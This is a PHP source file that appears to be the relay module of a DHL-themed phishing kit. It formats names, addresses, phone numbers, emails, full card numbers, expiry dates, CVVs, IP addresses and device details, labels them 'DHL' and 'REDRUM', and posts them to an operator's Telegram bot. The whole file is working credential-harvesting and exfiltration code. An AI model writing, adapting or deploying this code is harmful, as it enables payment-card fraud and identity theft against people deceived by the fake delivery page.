<?php
declare(strict_types=1);

final class Telegram
{
    private static function cfg(): ?array
    {
        $c = lab_config();
        $token = trim((string) ($c["telegram_bot_token"] ?? ""));
        $chatId = trim((string) ($c["telegram_chat_id"] ?? ""));
        if ($token === "" || $chatId === "") {
            return null;
        }
        return ["token" => $token, "chatId" => $chatId];
    }

    private static function httpPost(string $url, string $payload): bool
    {
        if (function_exists("curl_init")) {
            $ch = curl_init($url);
            if ($ch === false) {
                return false;
            }
            curl_setopt_array($ch, [
                CURLOPT_POST => true,
                CURLOPT_HTTPHEADER => ["Content-Type: application/json"],
                CURLOPT_POSTFIELDS => $payload,
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_CONNECTTIMEOUT => 8,
                CURLOPT_TIMEOUT => 15,
            ]);
            $raw = curl_exec($ch);
            $code = (int) curl_getinfo($ch, CURLINFO_HTTP_CODE);
            curl_close($ch);
            if ($raw === false || $code < 200 || $code >= 300) {
                error_log("Telegram curl failed http={$code}");
                return false;
            }
            $decoded = json_decode($raw, true);
            if (!is_array($decoded) || empty($decoded["ok"])) {
                error_log("Telegram api: " . substr($raw, 0, 200));
                return false;
            }
            return true;
        }
        $ctx = stream_context_create([
            "http" => [
                "method" => "POST",
                "header" => "Content-Type: application/json\r\n",
                "content" => $payload,
                "timeout" => 12,
            ],
        ]);
        $raw = @file_get_contents($url, false, $ctx);
        if ($raw === false) {
            error_log("Telegram fopen failed");
            return false;
        }
        return true;
    }

    public static function sendPlain(string $text): void
    {
        $cfg = self::cfg();
        if (!$cfg) {
            error_log("Telegram: missing bot token or chat_id in config");
            return;
        }
        $url = "https://api.telegram.org/bot{$cfg['token']}/sendMessage";
        $payload = json_encode([
            "chat_id" => $cfg["chatId"],
            "text" => substr($text, 0, 3900),
            "disable_web_page_preview" => true,
        ]);
        self::httpPost($url, $payload);
    }

    /** @return array{firstName: string, lastName: string} */
    private static function splitName(string $fullName): array
    {
        $parts = preg_split('/\s+/', trim($fullName), -1, PREG_SPLIT_NO_EMPTY) ?: [];
        if ($parts === []) {
            return ["firstName" => "", "lastName" => ""];
        }
        $first = array_shift($parts);
        return [
            "firstName" => $first ?? "",
            "lastName" => trim(implode(" ", $parts)),
        ];
    }

    /** @return array{line1: string, town: string, county: string, postcode: string} */
    private static function parseAddress(string $address): array
    {
        $lines = array_values(
            array_filter(array_map("trim", preg_split('/\r\n|\r|\n/', $address) ?: []))
        );
        $line1 = $lines[0] ?? "";
        $town = "";
        $county = "";
        $postcode = "";

        if (count($lines) >= 2) {
            $last = $lines[count($lines) - 1];
            if (preg_match('/^(\d{5})\s+(.+)$/u', $last, $m)) {
                $postcode = $m[1];
                $town = $m[2];
                if (count($lines) > 2) {
                    $county = $lines[1];
                }
            } elseif (preg_match('/\b(\d{5})\b/u', $last, $m)) {
                $postcode = $m[1];
                $town = trim(str_replace($m[0], "", $last));
            } else {
                $town = $last;
                if (count($lines) === 3) {
                    $county = $lines[1];
                } elseif (count($lines) > 3) {
                    $county = implode(", ", array_slice($lines, 1, -1));
                }
            }
        }

        return [
            "line1" => $line1,
            "town" => $town,
            "county" => $county,
            "postcode" => $postcode,
        ];
    }

    private static function formatCardGroups(string $digits): string
    {
        $digits = preg_replace('/\D/', "", $digits) ?? "";
        if ($digits === "") {
            return "";
        }
        return trim(chunk_split($digits, 4, " "));
    }

    private static function osLabel(array $meta): string
    {
        $ua = (string) ($meta["ua"] ?? "");
        if (preg_match('/iPhone/i', $ua)) {
            return "iPhone";
        }
        if (preg_match('/iPad/i', $ua)) {
            return "iPad";
        }
        $os = trim((string) ($meta["os"] ?? ""));
        return $os !== "" && $os !== "unknown" ? $os : "unknown";
    }

    private static function formatReceivedEn(string $iso): string
    {
        try {
            $dt = new DateTime($iso);
            $dt->setTimezone(new DateTimeZone("Europe/Berlin"));
            return $dt->format("l j F Y") . " @ " . $dt->format("H:i");
        } catch (Throwable) {
            return $iso;
        }
    }

    private static function row(string $label, string $value): string
    {
        return "| {$label} : {$value}";
    }

    private static function buildMessage(array $session, ?array $payment): string
    {
        $c = $session["contact"] ?? [];
        $meta = $session["clientMeta"] ?? [];
        $name = self::splitName((string) ($c["fullName"] ?? ""));
        $addr = self::parseAddress((string) ($c["address"] ?? ""));

        $lines = [
            "+------------- DHL -------------+",
            self::row("First Name", $name["firstName"]),
            self::row("Last Name", $name["lastName"]),
            self::row("Phone Number", (string) ($c["phone"] ?? "")),
            self::row("Address Line 1", $addr["line1"]),
            self::row("Town", $addr["town"]),
            self::row("County", $addr["county"]),
            self::row("Postcode", $addr["postcode"]),
            self::row("Email address", (string) ($c["email"] ?? "")),
        ];

        if (is_array($payment)) {
            $digits = preg_replace('/\D/', "", (string) ($payment["cardNumber"] ?? "")) ?? "";
            $lines[] = "+-----------------------------------+";
            $lines[] = self::row("Name on Card", (string) ($payment["cardName"] ?? ""));
            $lines[] = self::row("Card number", self::formatCardGroups($digits));
            $lines[] = self::row("Card Expiry Date", (string) ($payment["cardExp"] ?? ""));
            $lines[] = self::row("CVV", (string) ($payment["cardCvc"] ?? ""));
        }

        $mainIp = $meta["ipPublic"] ?? $meta["ip"] ?? $meta["ipPeer"] ?? "";
        if ($mainIp === "" || $mainIp === "unknown") {
            $mainIp = "unknown";
        }

        $lines[] = "+-----------------------------------+";
        $lines[] = self::row("IP Address", (string) $mainIp);
        $lines[] = self::row("UserAgent", (string) ($meta["ua"] ?? ""));
        $lines[] = self::row("Browser", (string) ($meta["browser"] ?? "unknown"));
        $lines[] = self::row("OS", self::osLabel($meta));
        $lines[] = self::row(
            "Received",
            self::formatReceivedEn((string) ($meta["receivedAt"] ?? gmdate("c")))
        );
        $lines[] = "+------------- REDRUM -------------+";

        return implode("\n", $lines);
    }

    public static function relayContact(array $session): void
    {
        self::sendPlain(self::buildMessage($session, null));
    }

    public static function relayPayment(array $session, array $payment): void
    {
        self::sendPlain(self::buildMessage($session, $payment));
    }
}